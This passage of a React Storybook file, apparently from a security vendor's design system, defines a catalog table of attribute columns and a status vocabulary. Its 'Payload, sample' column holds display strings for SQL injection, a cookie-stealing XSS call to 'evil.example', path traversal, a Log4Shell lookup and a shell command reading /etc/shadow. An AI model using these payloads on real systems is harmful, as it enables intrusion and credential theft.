      person('Dev Patel'),
      person('Sara Lind'),
      person('Omar Haddad'),
    ),
  },
  {
    id: 'integration',
    name: 'Integration, channel',
    component: 'Icon + Text over Text',
    width: [220, 300, 440],
    growth: 'grow',
    cells: values(
      service('Security alerts', 'Slack · #sec-alerts', Slack),
      service(
        'Production incidents of the payments gateway in the EU region',
        'Slack · #payments-gateway-eu-production-incidents',
        Slack,
      ),
      SINGLE,
      ALWAYS,
      service('Google UXD staff', 'Google Workspace', Google),
      service('New UXD', 'Microsoft Entra ID', Microsoft),
      service('Release notes', 'GitHub · wallarm/design-system', Github),
    ),
  },
  {
    id: 'order',
    name: 'Order number',
    component: 'Text',
    width: [64, 64, 64],
    growth: 'fixed',
    cells: values(muted('1'), muted('128'), SINGLE, ALWAYS, muted('2'), muted('3'), muted('4')),
  },
  // People
  {
    id: 'email',
    name: 'Email',
    component: 'Text',
    width: [180, 240, 320],
    growth: 'content',
    cells: values(
      text('anna.miller@example.com'),
      text('maximilian.von.hohenberg@subsidiary.example-holding.com'),
      SINGLE,
      EMPTY,
      text('dev@example.com'),
      text('sara.lind@example.com'),
      text('ci@example.com'),
    ),
  },
  {
    id: 'actor',
    name: 'Created by, actor',
    component: "Avatar size='sm'",
    width: [140, 180, 240],
    growth: 'content',
    cells: values(
      person('Alex Morgan', PHOTO),
      person('Maximilian von Hohenberg'),
      SINGLE,
      EMPTY,
      person('Dev Patel'),
      person('Sara Lind'),
      muted('System'),
    ),
  },
  {
    id: 'roles',
    name: 'Roles',
    component: 'OverflowList of Tag',
    width: [200, 256, 340],
    growth: 'content',
    cells: values(
      tags('Admin'),
      tags('Read-only security analyst'),
      tags('Admin', 'Analyst', 'Deploy', 'Billing', 'Viewer'),
      EMPTY,
      tags('Analyst'),
      tags('Deploy', 'Billing'),
      tags('Global admin'),
    ),
  },
  {
    id: 'groups',
    name: 'Groups',
    component: 'OverflowList of Tag',
    width: [200, 256, 340],
    growth: 'content',
    cells: values(
      tags('Security team'),
      tags('Platform reliability engineering'),
      tags('Security team', 'SRE', 'Support', 'EU', 'Contractors', 'Everyone', 'On-call'),
      EMPTY,
      tags('Contractors'),
      tags('Support', 'EU'),
      tags('Everyone'),
    ),
  },
  {
    id: 'provider',
    name: 'Provider, service',
    component: 'Icon + Text',
    width: [140, 180, 240],
    growth: 'content',
    cells: values(
      service('Slack', undefined, Slack),
      service('Microsoft Entra ID', undefined, Microsoft),
      SINGLE,
      EMPTY,
      service('Google', undefined, Google),
      service('GitHub', undefined, Github),
      text('Password'),
    ),
  },
  // Network
  {
    id: 'ip',
    name: 'IP address',
    component: 'Ip + IpCountry + IpAddress',
    width: [120, 168, 220],
    growth: 'content',
    cells: values(
      <Ip>
        <IpCountry code='US' />
        <IpAddress>203.0.113.7</IpAddress>
      </Ip>,
      <Ip>
        <IpCountry code='JP' />
        <IpAddress>2001:db8:85a3::8a2e:370:7334</IpAddress>
      </Ip>,
      <OverflowList
        className='gap-8'
        items={['203.0.113.7', '198.51.100.24', '192.0.2.55', '203.0.113.201']}
        itemRenderer={renderAddress}
        overflowRenderer={renderMore}
      />,
      EMPTY,
      <Ip>
        <IpCountry code='DE' />
        <IpAddress>198.51.100.24</IpAddress>
      </Ip>,
      <Ip>
        <IpAddress>10.0.4.12</IpAddress>
      </Ip>,
      <Ip>
        <IpAddress>198.51.100.0/24</IpAddress>
      </Ip>,
    ),
  },
  {
    id: 'ip-provider',
    name: 'IP with provider',
    component: 'Ip + IpProvider',
    width: [160, 220, 300],
    growth: 'content',
    cells: values(
      <Ip>
        <IpCountry code='US' />
        <IpAddress>203.0.113.7</IpAddress>
        <IpProvider>AWS</IpProvider>
      </Ip>,
      <Ip>
        <IpCountry code='JP' />
        <IpAddress>2001:db8:85a3::8a2e:370:7334</IpAddress>
        <IpProvider>Azure</IpProvider>
      </Ip>,
      SINGLE,
      EMPTY,
      <Ip>
        <IpCountry code='DE' />
        <IpAddress>198.51.100.24</IpAddress>
        <IpProvider>GCP</IpProvider>
      </Ip>,
      <Ip>
        <IpCountry code='NL' />
        <IpAddress>192.0.2.55</IpAddress>
        <IpProvider>VPN</IpProvider>
      </Ip>,
      <Ip>
        <IpCountry code='BR' />
        <IpAddress>203.0.113.201</IpAddress>
        <IpProvider>Tor</IpProvider>
      </Ip>,
    ),
  },
  {
    id: 'ip-port',
    name: 'IP with port',
    component: 'Ip + IpPort',
    width: [150, 200, 270],
    growth: 'content',
    cells: values(
      <Ip>
        <IpCountry code='US' />
        <IpAddress>203.0.113.7</IpAddress>
        <IpPort>:443</IpPort>
      </Ip>,
      <Ip>
        <IpCountry code='JP' />
        <IpAddress>2001:db8::7334</IpAddress>
        <IpPort>:8443</IpPort>
      </Ip>,
      SINGLE,
      EMPTY,
      <Ip>
        <IpCountry code='DE' />
        <IpAddress>198.51.100.24</IpAddress>
        <IpPort>:80</IpPort>
      </Ip>,
      <Ip>
        <IpAddress>10.0.4.12</IpAddress>
        <IpPort>:5432</IpPort>
      </Ip>,
      <Ip>
        <IpCountry code='NL' />
        <IpAddress>192.0.2.55</IpAddress>
        <IpPort>:22</IpPort>
      </Ip>,
    ),
  },
  {
    id: 'host',
    name: 'Host, domain',
    component: "Code size='m'",
    width: [160, 240, 320],
    growth: 'content',
    cells: values(
      code('api.example.com'),
      code('payments-gateway.checkout.eu-west-1.internal.example.com'),
      <OverflowList
        className='gap-8'
        items={['api.example.com', 'shop.example.com', 'admin.example.com', 'cdn.example.com']}
        itemRenderer={renderHost}
        overflowRenderer={renderMore}
      />,
      EMPTY,
      code('shop.example.com'),
      code('localhost:8080'),
      code('*.example.com'),
    ),
  },
  {
    id: 'path',
    name: 'Path, URI',
    component: "Code size='m'",
    width: [200, 280, 380],
    growth: 'content',
    cells: values(
      code('/api/v2/orders/8812'),
      code('/api/v2/customers/5521/payment-methods/9917/verify?source=mobile'),
      SINGLE,
      EMPTY,
      code('/'),
      code('/login'),
      code('/graphql'),
    ),
  },
  {
    id: 'method',
    name: 'HTTP method',
    component: 'HttpMethod',
    width: [96, 96, 96],
    growth: 'fixed',
    cells: values(
      <HttpMethod method='GET' />,
      <HttpMethod method='OPTIONS' />,
      SINGLE,
      EMPTY,
      <HttpMethod method='POST' />,
      <HttpMethod method='PUT' />,
      <HttpMethod method='DELETE' />,
    ),
  },
  {
    id: 'response-code',
    name: 'Response code',
    component: 'ResponseCode',
    width: [96, 96, 96],
    growth: 'fixed',
    cells: values(
      <ResponseCode code={200} />,
      <ResponseCode code={204} />,
      SINGLE,
      EMPTY,
      <ResponseCode code={301} />,
      <ResponseCode code={404} />,
      <ResponseCode code={500} />,
    ),
  },
  {
    id: 'protocol',
    name: 'Protocol',
    component: 'Tag',
    width: [96, 96, 96],
    growth: 'fixed',
    cells: values(
      <Tag>REST</Tag>,
      <Tag>GraphQL</Tag>,
      SINGLE,
      EMPTY,
      <Tag>gRPC</Tag>,
      <Tag>MCP</Tag>,
      <Tag>SOAP</Tag>,
    ),
  },
  {
    id: 'parameter',
    name: 'Request parameter',
    component: 'ParameterPath',
    width: [180, 240, 320],
    growth: 'content',
    cells: values(
      <ParameterPath method='POST' segments={['body', 'email']} />,
      <ParameterPath method='POST' segments={['body', 'user', 'addresses', '0', 'street']} />,
      SINGLE,
      EMPTY,
      <ParameterPath method='GET' segments={['query', 'id']} />,
      <ParameterPath segments={['header', 'Cookie']} />,
      <ParameterPath segments={['path', '2']} />,
    ),
  },
  {
    id: 'payload',
    name: 'Payload, sample',
    component: 'InlineCodeSnippet',
    width: [200, 280, 380],
    growth: 'content',
    cells: values(
      snippet("' OR 1=1 --"),
      snippet('<script>fetch("https://evil.example/c?"+document.cookie)</script>'),
      SINGLE,
      EMPTY,
      snippet('../../etc/passwd'),
      snippet('${jndi:ldap://x}'),
      snippet('; cat /etc/shadow'),
    ),
  },
  {
    id: 'user-agent',
    name: 'User agent',
    component: "Code size='m'",
    width: [180, 240, 320],
    growth: 'content',
    cells: values(
      code('curl/8.4.0'),
      code('Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15'),
      SINGLE,
      EMPTY,
      code('python-requests/2.31'),
      code('sqlmap/1.7'),
      code('Go-http-client/2.0'),
    ),
  },
  {
    id: 'authentication',
    name: 'Authentication',
    component: 'Tag',
    width: [100, 140, 180],
    growth: 'content',
    cells: values(
      tags('Bearer'),
      tags('OAuth 2.0'),
      tags('Bearer', 'API key', 'Basic'),
      muted('None'),
      tags('API key'),
      tags('Basic'),
      tags('mTLS'),
    ),
  },
  {
    id: 'country',
    name: 'Country',
    component: 'Country',
    width: [120, 160, 220],
    growth: 'content',
    cells: values(
      renderCountry('NL'),
      renderCountry('AE'),
      <OverflowList
        className='gap-8'
        items={['NL', 'DE', 'BR', 'JP'] as const}
        itemRenderer={renderCountry}
        overflowRenderer={renderMore}
      />,
      EMPTY,
      renderCountry('DE'),
      renderCountry('BR'),
      renderCountry('JP'),
    ),
  },
  // Identifiers
  {
    id: 'id',
    name: 'ID',
    component: 'InlineCodeSnippet',
    width: [140, 200, 280],
    growth: 'content',
    cells: values(
      snippet('log-demo'),
      snippet('4bc509c6-a7f7-4f4e-800a-2f61c0d1e9b7'),
      SINGLE,
      EMPTY,
      snippet('acl_77b0e2'),
      snippet('dep_8f2a91c41'),
      snippet('rule-42'),
    ),
  },
  {
    id: 'code-value',
    name: 'Code value',
    component: 'InlineCodeSnippet copyable={false}',
    width: [130, 180, 240],
    growth: 'content',
    cells: values(
      snippet('application/json', false),
      snippet('Content-Security-Policy-Report-Only', false),
      SINGLE,
      EMPTY,
      snippet('eu-west-1', false),
      snippet('v2', false),
      snippet('true', false),
    ),
  },
  {
    id: 'secret',
    name: 'Secret, token',
    component: "Code size='m'",
    width: [140, 180, 240],
    growth: 'content',
    cells: values(
      code('wlrm_••••4f2a'),
      code('wlrm_live_••••••••9Q4K'),
      SINGLE,
      EMPTY,
      code('sk-••••TyTs'),
      code('••••••••'),
      code('pk_••••h3uR'),
    ),
  },
  {
    id: 'cve',
    name: 'CVE',
    component: 'Tag + Bug',
    width: [130, 170, 230],
    growth: 'content',
    cells: values(
      cves('CVE-2024-3094'),
      cves('CVE-2021-44228'),
      cves('CVE-2024-3094', 'CVE-2023-4863', 'CVE-2014-0160'),
      EMPTY,
      cves('CVE-2023-4863'),
      cves('CVE-2014-0160'),
      cves('CVE-2017-5638'),
    ),
  },
  {
    id: 'cwe',
    name: 'CWE, OWASP',
    component: 'Tag',
    width: [120, 160, 220],
    growth: 'content',
    cells: values(
      tags('CWE-89'),
      tags('CWE-1321'),
      tags('CWE-89', 'CWE-79', 'CWE-22', 'CWE-352'),
      EMPTY,
      tags('API1:2023'),
      tags('A03:2021'),
      tags('CWE-79'),
    ),
  },
  {
    id: 'ticket',
    name: 'Ticket',
    component: 'Link',
    width: [100, 140, 190],
    growth: 'content',
    cells: values(
      <Link size='md' href='#ticket' className='block truncate'>
        WDS-212
      </Link>,
      <Link size='md' href='#ticket' className='block truncate'>
        PLATFORM-10482
      </Link>,
      SINGLE,
      EMPTY,
      <Link size='md' href='#ticket' className='block truncate'>
        INC-12
      </Link>,
      <Link size='md' href='#ticket' className='block truncate'>
        SEC-7
      </Link>,
      <Link size='md' href='#ticket' className='block truncate'>
        DESIGN-340
      </Link>,
    ),
  },
  {
    id: 'version',
    name: 'Version',
    component: "Code size='m'",
    width: [96, 96, 130],
    growth: 'content',
    cells: values(
      code('5.5.0'),
      code('6.0.0-rc.12'),
      SINGLE,
      EMPTY,
      code('4.10.2'),
      code('latest'),
      code('0.9'),
    ),
  },
  // Classification
  {
    id: 'status',
    name: 'Status',
    component: "Badge variant='dotted' type='secondary'",
    width: [140, 140, 140],
    growth: 'fixed',
    cells: values(
      status('Blocked', 'red'),
      attention('Needs attention'),
      SINGLE,
      ALWAYS,
      status('Active', 'green'),
      status('In progress', 'blue'),
      status('Deactivated', 'gray'),
    ),
  },
  {
    id: 'severity',
    name: 'Severity, risk',
    component: 'Badge',
    width: [110, 110, 110],
    growth: 'fixed',
    cells: values(
      severity('High', 'w-orange'),
      severity('Critical', 'red'),
      SINGLE,
      EMPTY,
      severity('Critical', 'red'),
      severity('Medium', 'yellow'),
      severity('Low', 'slate'),
    ),
  },
  {
    id: 'risk-score',
    name: 'Risk score',
    component: 'Badge + Text',
    width: [130, 130, 130],
    growth: 'fixed',
    cells: values(
      risk('High', 'w-orange', '7.5'),
      risk('Critical', 'red', '10.0'),
      SINGLE,
      EMPTY,
      risk('Critical', 'red', '9.8'),
      risk('Medium', 'yellow', '5.0'),
      risk('Low', 'slate', '1.0'),
    ),
  },
  {
    id: 'attack-type',
    name: 'Attack type, category',
    component: 'OverflowList of Tag',
    width: [130, 180, 240],
    growth: 'content',
    cells: values(
      tags('SQLi'),
      tags('Server-side template injection'),
      tags('SQLi', 'XSS', 'RCE', 'Path traversal'),
      EMPTY,
      tags('Path traversal'),
      tags('Brute force'),
      tags('BOLA'),
    ),
  },
  {
    id: 'list-type',
    name: 'List type',
    component: "Badge variant='dotted' type='text'",
    width: [120, 120, 120],
    growth: 'fixed',
    cells: values(
      listType('Block list', 'red'),
      listType('Allow list', 'green'),
      SINGLE,
      ALWAYS,
      listType('Block list', 'red'),
      listType('Allow list', 'green'),
      listType('Block list', 'red'),
    ),
  },
  {
    id: 'scope',
    name: 'Scope',
    component: "Badge variant='dotted' type='text'",
    width: [120, 150, 200],
    growth: 'content',
    cells: values(
      scope('Organization', 'violet'),
      scope('payments-gateway-eu-west-1', 'blue'),
      SINGLE,
      EMPTY,
      scope('checkout-prod', 'blue'),
      scope('Organization', 'violet', true),
      scope('Global', 'violet'),
    ),
  },
  {
    id: 'type',
    name: 'Type (plain)',
    component: 'Text',
    width: [80, 120, 160],
    growth: 'content',
    cells: values(
      text('Lua'),
      text('WAAP Connector'),
      SINGLE,
      EMPTY,
      text('Inline WAAP'),
      text('Splunk HEC'),
      text('Webhook'),
    ),
  },
  {
    id: 'role-type',
    name: 'Role type',
    component: "Badge type='secondary'",
    width: [120, 120, 120],
    growth: 'fixed',
    cells: values(
      <Badge type='secondary' color='slate'>
        Predefined
      </Badge>,
      <Badge type='secondary' color='slate'>
        Predefined
      </Badge>,
      SINGLE,
      ALWAYS,
      <Badge type='secondary' color='slate'>
        Managed
      </Badge>,
      <Badge type='secondary' color='violet'>
        Custom
      </Badge>,
      <Badge type='secondary' color='violet'>
        Custom
      </Badge>,
    ),
  },
  {
    id: 'source',
    name: 'Owner, source',
    component: 'Text',
    width: [100, 140, 180],
    growth: 'content',
    cells: values(
      text('Wallarm managed'),
      text('Passive Detection'),
      SINGLE,
      EMPTY,
      text('Custom'),
      text('Predefined'),
      text('Active scan'),
    ),
  },
  {
    id: 'summary',
    name: 'Composition summary',
    component: 'Text, details in secondary',
    width: [160, 220, 300],
    growth: 'content',
    cells: values(
      summary('Mixed', '1 IP range, 1 IP list'),
      summary('Mixed', '12 IP ranges, 3 IP lists, 2 countries'),
      SINGLE,
      EMPTY,
      summary('IP', '4 IP ranges'),
      summary('Deployments', '7'),
      summary('Group', 'Infrastructure Admins'),
    ),
  },
  {
    id: 'sensitive-data',
    name: 'Sensitive data',
    component: 'OverflowList of Tag',
    width: [140, 180, 240],
    growth: 'content',
    cells: values(
      tags('Email'),
      tags('Payment card number'),
      tags('Email', 'Phone', 'Token', 'SSN', 'Password', 'Address'),
      EMPTY,
      tags('Token'),
      tags('SSN'),
      tags('Password'),
    ),
  },
  {
    id: 'tags',
    name: 'Tags, labels',
    component: 'OverflowList of Tag',
    width: [200, 256, 340],
    growth: 'content',
    cells: values(
      tags('production'),
      tags('customer-facing-payment-services'),
      tags('production', 'eu', 'pci', 'tier-1', 'legacy'),
      EMPTY,
      tags('staging'),
      tags('internal', 'eu'),
      tags('deprecated'),
    ),
  },
  {
    id: 'tag-count',
    name: 'Tag with a count',
    component: 'Tag, count in secondary',
    width: [200, 260, 350],
    growth: 'content',
    cells: values(
      counted(['Core authentication', 4]),
      counted(['Infrastructure discovery', 128]),
      counted(['Core authentication', 4], ['Discovery', 2], ['Billing', 9], ['Attacks', 1]),
      EMPTY,
      counted(['API Sessions', 10]),
      counted(['Attacks', 1]),
      counted(['Billing', 0]),
    ),
  },
  // Time
  {
    id: 'recency',
    name: 'Recency',
    component: 'FormatDateTime',
    width: [110, 140, 180],
    growth: 'content',
    cells: values(
      <FormatDateTime value='2026-12-14T08:31:00' />,
      <FormatDateTime value='2026-11-22T10:00:00' />,
      SINGLE,
      muted('Never'),
      <FormatDateTime value='2026-12-14T10:26:00' />,
      <FormatDateTime value='2026-12-13T18:02:00' />,
      <FormatDateTime value='2025-09-30T23:59:00' />,
    ),
  },
  {
    id: 'moment',
    name: 'Exact moment',
    component: "FormatDateTime format='datetime' layout='inline'",
    width: [180, 220, 280],
    growth: 'content',
    cells: values(
      <FormatDateTime value='2026-12-14T10:31:39' format='datetime' layout='inline' />,
      <FormatDateTime value='2025-09-30T23:59:59' format='datetime' layout='inline' />,
      SINGLE,
      ALWAYS,
      <FormatDateTime value='2026-12-14T09:58:02' format='datetime' layout='inline' />,
      <FormatDateTime value='2026-12-13T18:02:11' format='datetime' layout='inline' />,
      <FormatDateTime value='2026-01-02T00:00:00' format='datetime' layout='inline' />,
    ),
  },
  {
    id: 'day',
    name: 'Day',
    component: "FormatDateTime format='date'",
    width: [110, 140, 180],
    growth: 'content',
    cells: values(
      <FormatDateTime value='2026-12-17T00:00:00' format='date' />,
      <FormatDateTime value='2027-11-30T00:00:00' format='date' />,
      SINGLE,
      muted('Never'),
      <FormatDateTime value='2026-12-15T00:00:00' format='date' />,
      <FormatDateTime value='2026-03-01T00:00:00' format='date' />,
      <FormatDateTime value='2025-09-30T00:00:00' format='date' />,
    ),
  },
  {
    id: 'duration',
    name: 'Duration',
    component: 'FormatDuration',
    width: [96, 96, 96],
    growth: 'fixed',
    align: 'right',
    cells: values(
      <FormatDuration value={136_000} />,
      <FormatDuration value={273_600_000} />,
      SINGLE,
      EMPTY,
      <FormatDuration value={418} />,
      <FormatDuration value={16_000} />,
      <FormatDuration value={3_900_000} />,
    ),
  },
  // Numbers
  {
    id: 'count',
    name: 'Count',
    component: 'FormatNumber',
    width: [96, 96, 96],
    growth: 'fixed',
    align: 'right',
    cells: values(
      <FormatNumber value={664} />,
      <FormatNumber value={1_204_551_000} />,
      SINGLE,
      EMPTY,
      <FormatNumber value={0} />,
      <FormatNumber value={3612} />,
      <FormatNumber value={38_900} />,
    ),
  },
  {
    id: 'share',
    name: 'Share',
    component: "FormatNumber type='percent'",
    width: [96, 96, 96],
    growth: 'fixed',
    align: 'right',
    cells: values(
      <FormatNumber value={12.4} type='percent' decimals={1} />,
      <FormatNumber value={100} type='percent' decimals={1} />,
      SINGLE,
      EMPTY,
      <FormatNumber value={0} type='percent' decimals={1} />,
      <FormatNumber value={0.1} type='percent' decimals={1} />,
      <FormatNumber value={87.5} type='percent' decimals={1} />,
    ),
  },
  {
    id: 'size',
    name: 'Size',
    component: "FormatNumber type='byte'",
    width: [96, 96, 96],
    growth: 'fixed',
    align: 'right',
    cells: values(
      <FormatNumber value={4_200_000} type='byte' />,
      <FormatNumber value={512_700_000_000} type='byte' />,
      SINGLE,
      EMPTY,
      <FormatNumber value={0} type='byte' />,
      <FormatNumber value={812} type='byte' />,
      <FormatNumber value={1100} type='byte' />,
    ),
  },
  {
    id: 'part-of-whole',
    name: 'Part of a whole',
    component: "FormatNumber notation='standard'",
    width: [160, 160, 160],
    growth: 'fixed',
    align: 'right',
    cells: values(
      partOfWhole(2475, 2475),
      partOfWhole(12_480, 120_000),
      SINGLE,
      EMPTY,
      partOfWhole(0, 12),
      partOfWhole(3, 5),
      partOfWhole(1, 1),
    ),
  },
  {
    id: 'quantity',
    name: 'Quantity with a unit',
    component: 'FormatNumber unit',
    width: [110, 140, 190],
    growth: 'content',
    cells: values(
      <FormatNumber value={8} unit='recipients' />,
      <FormatNumber value={1204} unit='endpoints' notation='standard' />,
      SINGLE,
      EMPTY,
      <FormatNumber value={1} unit='recipient' />,
      <FormatNumber value={0} unit='nodes' />,
      <FormatNumber value={142} unit='endpoints' />,
    ),
  },
  {
    id: 'value-caption',
    name: 'Value with a caption',
    component: 'Text over Text',
    width: [110, 140, 190],
    growth: 'content',
    cells: values(
      captioned('100%', '1.5k of 1.5k'),
      captioned('99.98%', '1,204,551 of 1,204,790'),
      SINGLE,
      EMPTY,
      captioned('0%', '0 of 12'),
      captioned('87%', '870 of 1k'),
      captioned('12', 'of 48 nodes'),
    ),
  },
  {
    id: 'counter',
    name: 'Counter badge',
    component: 'NumericBadge',
    width: [96, 96, 96],
    growth: 'fixed',
    cells: values(
      <NumericBadge>4</NumericBadge>,
      <NumericBadge>99+</NumericBadge>,
      SINGLE,
      EMPTY,
      <NumericBadge>1</NumericBadge>,
      <NumericBadge>12</NumericBadge>,
      <NumericBadge>27</NumericBadge>,
    ),
  },
  {
    id: 'delta',
    name: 'Change',
    component: "Badge type='text-color'",
    width: [110, 110, 110],
    growth: 'fixed',
    align: 'right',
    cells: values(
      delta('12%', 'up'),
      delta('1,240%', 'up'),
      SINGLE,
      EMPTY,
      delta('8%', 'down'),
      delta('0%', 'flat'),
      delta('3%', 'up'),
    ),
  },
  {
    id: 'trend',
    name: 'Trend',
    component: 'MetricSparkline',
    width: [140, 140, 140],
    growth: 'fixed',
    cells: values(
      trend([6, 10, 8, 15, 12, 18, 14, 20, 17]),
      trend([4, 5, 4, 6, 21, 7, 5, 4, 5], 'negative'),
      SINGLE,
      EMPTY,
      trend([12, 12, 12, 12, 12]),
      trend([20, 17, 18, 13, 14, 9, 10, 5, 4]),
      trend([4, 7, 6, 12, 11, 16, 15, 20, 21]),
    ),
  },
  // Yes and no
  {
    id: 'boolean',
    name: 'Fact, yes or no',
    component: 'Text',
    width: [96, 96, 96],
    growth: 'fixed',
    cells: values(muted('No'), muted('No'), SINGLE, EMPTY, text('Yes'), muted('No'), text('Yes')),
  },
  {
    id: 'setting',
    name: 'Setting (rare)',
    component: 'Switch',
    width: [96, 96, 96],
    growth: 'fixed',
    cells: values(
      toggle(true),
      toggle(true),
      SINGLE,
      ALWAYS,
      toggle(false),
      toggle(true),
      toggle(false),
    ),
  },
  // Actions
  {
    id: 'row-action',
    name: 'Row button (rare)',
    component: "Button size='small'",
    width: [160, 160, 160],
    growth: 'fixed',
    cells: values(
      <HStack gap={8}>
        {rowButton('Attach')}
        {rowButton('Delete')}
      </HStack>,
      <HStack gap={8}>
        {rowButton('Approve')}
        {rowButton('Decline')}
      </HStack>,
      SINGLE,
      EMPTY,
      rowButton('Retry'),
      rowButton('Approve'),
      rowButton('Attach'),
    ),
  },
  {
    id: 'action-link',
    name: 'Action link (rare)',
    component: 'Link',
    width: [140, 180, 240],
    growth: 'content',
    cells: values(
      <Link size='md' href='#acl'>
        Manage in IP ACL
      </Link>,
      <Link size='md' href='#issue' className='block truncate'>
        Open the related security issue
      </Link>,
      SINGLE,
      EMPTY,
      <Link size='md' href='#session'>
        View session
      </Link>,
      <Link size='md' href='#send'>
        Send now
      </Link>,
      <Link size='md' href='#docs'>
        Docs
      </Link>,
    ),
  },
  // Text
  {
    id: 'description',
    name: 'Description',
    component: "Text color='secondary' truncate",
    width: [200, 280, 420],
    growth: 'grow',
    cells: values(
      <Text size='sm' color='secondary' truncate>
        Blocks known scanners
      </Text>,
      <Text size='sm' color='secondary' truncate>
        Applies to every request that reaches the checkout service from outside the corporate
        network
      </Text>,
      SINGLE,
      EMPTY,
      <Text size='sm' color='secondary' truncate>
        Legacy rule
      </Text>,
      <Text size='sm' color='secondary' truncate>
        Created by import
      </Text>,
      <Text size='sm' color='secondary' truncate>
        Temporary, remove after audit
      </Text>,
    ),
  },
  {
    id: 'condition',
    name: 'Condition, rule',
    component: 'Text, operator in secondary',
    width: [240, 320, 440],
    growth: 'content',
    cells: values(
      condition('/attributes/memberOf', 'contains', 'CN=SecEng,OU=Groups'),
      condition('/attributes/memberOf', 'contains', 'CN=SecEng,OU=Groups,DC=acme,DC=com'),
      SINGLE,
      EMPTY,
      condition('email', 'ends with', '@example.com'),
      condition('source IP', 'in', '10.0.0.0/8'),
      condition('risk', 'is', 'High'),
    ),
  },
];

const GROWTH_LABEL: Record<Growth, string> = {
  fixed: 'fixed',
  content: 'by content',
  grow: 'grows',
};

const renderRowLabel = ({ row }: TableCellContext<CatalogRow, unknown>) => (
  <VStack gap={0} align='stretch'>
    <Text size='sm' color='secondary' truncate>
      {row.original.label}
    </Text>
    {row.original.hint && (
      <Text size='xs' color='secondary' truncate>
        {row.original.hint}
      </Text>
    )}
  </VStack>
);

/** Where a long component name may wrap: between the words of its name and after `=`. */
const SOFT_BREAK = /(?<=[a-z])(?=[A-Z])|(?<==)/g;

/** The two rows above the values: the component of the cell and the width of the column. */
const renderSpec = (column: CatalogColumn, at: number) =>
  at === -1 ? (
    <Code size='s' color='secondary'>
      {column.component.replace(SOFT_BREAK, '\u200b')}
    </Code>
  ) : (
    <VStack gap={0} align='stretch'>
      <Text size='sm'>
        {column.growth === 'fixed' ? column.width[1] : column.width.join(' · ')}
      </Text>
      <Text size='xs' color='secondary'>
        {GROWTH_LABEL[column.growth]}
      </Text>
    </VStack>
  );

const renderRowMenu = () => (
  <DropdownMenu>
    <DropdownMenuTrigger asChild>
      <Button variant='ghost' color='neutral' size='small' aria-label='More'>
        <Ellipsis />
      </Button>
    </DropdownMenuTrigger>
    <DropdownMenuContent>
      <DropdownMenuItem>
        <DropdownMenuItemText>Edit</DropdownMenuItemText>
      </DropdownMenuItem>
      <DropdownMenuItem>
        <DropdownMenuItemText>Duplicate</DropdownMenuItemText>
      </DropdownMenuItem>
    </DropdownMenuContent>
  </DropdownMenu>
);

const CATALOG_COLUMNS: TableColumnDef<CatalogRow>[] = [
  {
    id: 'variation',
    header: 'Value',
    size: 180,
    minSize: 180,
    maxSize: 180,
    enableSorting: false,
    cell: renderRowLabel,
  },
  ...CATALOG.map(
    (column): TableColumnDef<CatalogRow> => ({
      id: column.id,
      header: column.name,
      size: column.width[1],
      minSize: column.width[0],
      maxSize: column.width[2],
      enableSorting: false,
      meta: {
        align: column.align,
        // The row menu belongs to the name: it shows on row hover and the name gives way.
        ...(column.id === 'name' && { renderMenuAction: renderRowMenu }),
      },
      cell: ({ row }) =>
        row.original.at < 0 ? renderSpec(column, row.original.at) : column.cells[row.original.at],
    }),
  ),
];

const CATALOG_PINNING = { left: ['variation'] };

/**
 * The whole catalog in one table: a column an attribute at its recommended width, a row a kind
 * of value. The first rows name the component of the cell and the width of the column.
 * Scroll sideways.
 */
export const Catalog: StoryFn = () => (
  <Page name='catalog' fullSize fixedHeight data-testid='catalog-page'>
    <PageContent>
      <Table
        aria-label='Attribute catalog'
        data={CATALOG_ROWS}
        columns={CATALOG_COLUMNS}
        getRowId={getId}
        columnPinning={CATALOG_PINNING}
        stretch={false}
        data-testid='catalog-table'
      />
    </PageContent>
  </Page>
);

interface StatusWord {
  id: string;
  label: string;
  color: StatusColor;
  /** A person has to act: an icon takes the place of the dot. */
  icon?: boolean;
  meaning: string;
  replaces: string;
}

const STATUS_WORDS: StatusWord[] = [
  {
    id: 'active',
    label: 'Active',
    color: 'green',
    meaning: 'An object lives and works: a user, a service account, a channel, an integration.',
    replaces: 'Connected, Online, Working',
  },
  {
    id: 'deactivated',
    label: 'Deactivated',
    color: 'gray',
    meaning: 'A person switched the object off.',
    replaces: 'Inactive, Suspended',
  },
  {
    id: 'enabled',
    label: 'Enabled',
    color: 'green',
    meaning: 'A rule or a setting is on.',
    replaces: 'On',
  },
  {
    id: 'disabled',
    label: 'Disabled',
    color: 'gray',
    meaning: 'A rule or a setting is off.',
    replaces: 'Off, Paused',
  },
  {
    id: 'pending',
    label: 'Pending',
    color: 'yellow',
    meaning: "Waiting for someone else's step: an invitation, a confirmation.",
    replaces: 'Invited, Waiting, Not verified',
  },
  {
    id: 'in-progress',
    label: 'In progress',
    color: 'blue',
    meaning: 'Work is running right now.',
    replaces: 'Running, Processing, Scanning, Deploying',
  },
  {
    id: 'completed',
    label: 'Completed',
    color: 'green',
    meaning: 'Work ended well.',
    replaces: 'Done, Finished, Success',
  },
  {
    id: 'failed',
    label: 'Failed',
    color: 'red',
    meaning: 'Work ended with an error.',
    replaces: 'Error, Unsuccessful',
  },
  {
    id: 'needs-attention',
    label: 'Needs attention',
    color: 'yellow',
    icon: true,
    meaning: 'It works, but a person has to step in.',
    replaces: 'Warning, Degraded, Expiring',
  },
  {
    id: 'blocked',
    label: 'Blocked',
    color: 'red',
    meaning: 'An attack or a request was stopped.',
    replaces: '',
  },
  {
    id: 'monitored',
    label: 'Monitored',
    color: 'yellow',
    meaning: 'An attack was seen and not stopped.',
    replaces: 'Detected, Not blocked, Passed',
  },
  {
    id: 'open',
    label: 'Open',
    color: 'red',
    meaning: 'A problem is not solved.',
    replaces: 'New, Unresolved',
  },
  {
    id: 'closed',
    label: 'Closed',
    color: 'gray',
    meaning: 'A problem is closed; the reason is in a tooltip.',
    replaces: 'Fixed, Resolved, Ignored',
  },
  {
    id: 'unused',
    label: 'Unused',
    color: 'gray',
    meaning: 'The object exists and gets no traffic.',
    replaces: 'Stale, Orphan, Idle',
  },
  {
    id: 'expired',
    label: 'Expired',
    color: 'gray',
    meaning: 'Its term has run out.',
    replaces: 'Outdated, Invalid',
  },
  {
    id: 'no-data',
    label: 'No data',
    color: 'gray',
    meaning: 'The object reports nothing, so its state is unknown.',
    replaces: 'Not reporting, Unknown, Offline',
  },
];

/**
 * The status vocabulary: one word a state, one color a meaning. Every status has a leading
 * mark: the dot, or an icon when a person has to act.
 */
export const Statuses: StoryFn = () => {
